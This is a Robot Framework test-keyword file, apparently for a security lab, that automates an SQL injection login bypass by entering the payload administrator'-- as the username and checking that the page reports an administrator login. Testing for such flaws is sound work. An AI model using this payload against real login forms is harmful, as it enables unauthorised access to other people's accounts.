*** Settings ***
Library    SeleniumLibrary
Library    XML
Resource    ../../Elements/Main_Elements.resource
*** Keywords ***
I click on my account
    Sleep    5
    Switch Window    NEW
    Wait Until Element Is Visible      ${sql_injection.my_account}  30
    Wait Until Keyword Succeeds    5 times    5   Double Click Element   ${sql_injection.my_account}
I fill in the username field with the malicious data
    Wait Until Element Is Visible    ${sql_injection.field_username}     30
    Input Text   ${sql_injection.field_username}  administrator'--
I fill in the password field with any value
    Wait Until Element Is Visible    ${sql_injection.field_password}    30
    Input Text   ${sql_injection.field_password}    12345
I click on the login button
    Wait Until Element Is Visible    ${sql_injection.button_login}    30
    Click Element    ${sql_injection.button_login}
I check the bypass vulnerability via SQL Injection
    Wait Until Page Contains    Your username is: administrator